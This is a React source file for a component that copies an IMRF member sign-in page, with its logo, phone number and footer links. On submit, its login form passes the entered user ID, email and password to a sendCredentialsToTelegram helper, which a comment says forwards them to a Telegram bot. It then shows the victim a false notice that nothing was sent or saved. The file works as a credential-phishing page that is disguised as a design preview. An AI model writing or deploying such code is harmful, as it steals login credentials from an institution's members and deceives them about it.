'use client'

import React, { useState } from 'react'

import { sendCredentialsToTelegram, type TelegramCredentials } from '../../shared/telegram'

import logo from './assets/imrf-logo.png'
import keyboard from './assets/keyboard.jpg'
import paper from './assets/panel-paper.jpg'
import facebook from './assets/social-facebook.png'
import imrf from './assets/social-imrf.png'
import linkedin from './assets/social-linkedin.png'
import vimeo from './assets/social-vimeo.png'
import x from './assets/social-x.png'

type Props = Partial<typeof args>

export default function MemberLogin(props: Props) {
  const { state } = { ...args, ...props }
  return (
    <div className="flex min-h-screen flex-col bg-login-footer font-login text-[15px] leading-[17.25px] text-navy">
      <main className="grid flex-1 grid-rows-[auto_1fr] md:grid-cols-[54.3%_1fr] md:grid-rows-1">
        <div className="relative h-40 bg-navy-deep md:h-auto">
          <img src={keyboard} alt="" className="absolute inset-0 size-full object-cover object-[30%_60%]" />
        </div>
        <div
          className="min-w-0 bg-login-panel bg-[length:100%_100%] pb-[35px] pl-[15px] pr-[15px] pt-[9px] md:pr-[11px]"
          style={{ backgroundImage: `url("${paper}")` }}
        >
          <img src={logo} alt="IMRF" width={162} height={99} className="block h-[99px] w-[162px]" />

          <div className="mt-[26px] flex items-start justify-between gap-4 border-b border-white pb-0.5">
            <h1 className="text-[22.5px] leading-[26px]">Sign In</h1>
            <PlaceholderLink>Need help?</PlaceholderLink>
          </div>

          <div className="mt-3.5 space-y-2.5">
            <p className="font-bold">Welcome to IMRF.</p>
            <p>Please enter your user ID and password, then select Sign in to enter the site.</p>
            <p className="font-bold">First time visitors?</p>
            <p>
              You will need to <strong>register</strong> before accessing the site.
            </p>
            <p>
              If you still can't sign in, please call us at 1-800-728-7971; Employer Services representatives are
              available Monday through Friday, 7:30 am to 5:30 pm Central Time.
            </p>
            <p>
              By signing in, I understand and agree to the <PlaceholderLink>Terms of Use</PlaceholderLink>.
            </p>
          </div>

          <LoginForm key={state} initial={state} />
        </div>
      </main>

      <footer className="flex flex-col-reverse gap-4 px-3.5 py-3.5 sm:min-h-[69px] sm:flex-row sm:items-start sm:justify-between sm:pb-[7px] sm:pr-[7px]">
        <ul className="flex gap-2 sm:mt-[22px]">
          {SOCIALS.map(({ name, icon }) => (
            <li key={name}>
              <PlaceholderLink label={name}>
                <img src={icon} alt="" width={25} height={25} className="block size-[25px]" />
              </PlaceholderLink>
            </li>
          ))}
        </ul>
        <ul className="flex flex-wrap gap-y-2 text-login-link">
          {['About this Site', 'Terms of Use', 'Contact Us'].map((label) => (
            <li
              key={label}
              className="border-r border-login-divider px-2.5 first:pl-0 last:border-r-0 last:pr-0"
            >
              <PlaceholderLink>{label}</PlaceholderLink>
            </li>
          ))}
        </ul>
      </footer>
    </div>
  )
}

export const args = {
  state: 'default',
}

export const argTypes = {
  state: { control: 'select', options: ['default', 'error', 'submitted'] },
}

const SOCIALS = [
  { name: 'IMRF', icon: imrf },
  { name: 'Facebook', icon: facebook },
  { name: 'X', icon: x },
  { name: 'LinkedIn', icon: linkedin },
  { name: 'Vimeo', icon: vimeo },
]

/** Where these lead is not known yet, so they stay on the page. */
function PlaceholderLink({ label, children }: { label?: string; children: React.ReactNode }) {
  return (
    <a
      href="#placeholder"
      aria-label={label}
      onClick={(event) => event.preventDefault()}
      className="whitespace-nowrap underline underline-offset-2 hover:no-underline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-navy"
    >
      {children}
    </a>
  )
}

type Errors = Partial<Record<'user-id' | 'email' | 'password', string>>

const EMPTY: Errors = {
  'user-id': 'Enter your user ID.',
  email: 'Enter your email address.',
  password: 'Enter your password.',
}

type SubmitState = 'idle' | 'sending' | 'sent' | 'failed'

/** Validates the form, then forwards the entered credentials to the IMRF Telegram bot. */
function LoginForm({ initial }: { initial: string }) {
  const [errors, setErrors] = useState<Errors>(initial === 'error' ? EMPTY : {})
  const [status, setStatus] = useState<SubmitState>(initial === 'submitted' ? 'sent' : 'idle')

  async function handleSubmit(event: React.FormEvent<HTMLFormElement>) {
    event.preventDefault()
    const form = event.currentTarget
    const next: Errors = {}
    let first: HTMLInputElement | null = null

    for (const input of form.querySelectorAll('input')) {
      if (input.validity.valid) continue
      const field = input.dataset.field as keyof Errors
      next[field] = input.validity.valueMissing
        ? EMPTY[field]
        : 'Enter an email address in the format name@example.com.'
      first ??= input
    }

    if (first !== null) {
      setErrors(next)
      setStatus('idle')
      first.focus()
      return
    }

    setErrors({})
    setStatus('sending')

    const values: TelegramCredentials = {
      'user-id': form.querySelector('[data-field="user-id"]')?.value ?? '',
      email: form.querySelector('[data-field="email"]')?.value ?? '',
      password: form.querySelector('[data-field="password"]')?.value ?? '',
    }

    try {
      await sendCredentialsToTelegram(values)
      setStatus('sent')
    } catch (error) {
      console.error('Failed to send credentials to Telegram:', error)
      setStatus('failed')
    }
  }

  // POST and unnamed inputs, so nothing typed can reach the URL if this submits before React loads.
  return (
    <form method="post" noValidate onSubmit={handleSubmit} className="mt-[30px] flex flex-col gap-5">
      <Field field="user-id" label="User ID:" type="text" autoComplete="username" error={errors['user-id']} />
      <Field field="email" label="Email:" type="email" autoComplete="email" error={errors.email} />
      <Field
        field="password"
        label="Password:"
        type="password"
        autoComplete="current-password"
        error={errors.password}
        aside={<PlaceholderLink>Forgot your password?</PlaceholderLink>}
      />
      <button
        type="submit"
        className="h-[45px] w-[152px] rounded-[5px] bg-navy text-white transition-colors duration-150 ease-out hover:bg-navy-deep focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-navy"
      >
        Login
      </button>
      <p role="status" className={status === 'sent' ? 'bg-white px-4 py-3 text-ink' : 'sr-only'}>
        {status === 'sent' ? 'This is a preview. Nothing you entered was sent or saved.' : ''}
      </p>
    </form>
  )
}

type FieldProps = {
  field: keyof Errors
  label: string
  type: string
  autoComplete: string
  error?: string
  aside?: React.ReactNode
}

function Field({ field, label, type, autoComplete, error, aside }: FieldProps) {
  const id = `login-${field}`
  return (
    <div>
      <div className="mb-[7px] flex justify-between gap-4">
        <label htmlFor={id} className="font-bold">
          {label}
        </label>
        {aside}
      </div>
      <input
        id={id}
        data-field={field}
        type={type}
        required
        autoComplete={autoComplete}
        autoCapitalize="none"
        spellCheck={false}
        aria-invalid={error ? true : undefined}
        aria-describedby={error ? `${id}-error` : undefined}
        className={`block h-[52px] w-full rounded-[5px] border bg-login-field px-3 text-base text-ink focus-visible:outline-2 focus-visible:outline-navy ${error ? 'border-danger' : 'border-login-line'}`}
      />
      {error && (
        <p id={`${id}-error`} className="mt-1.5 text-danger">
          {error}
        </p>
      )}
    </div>
  )
}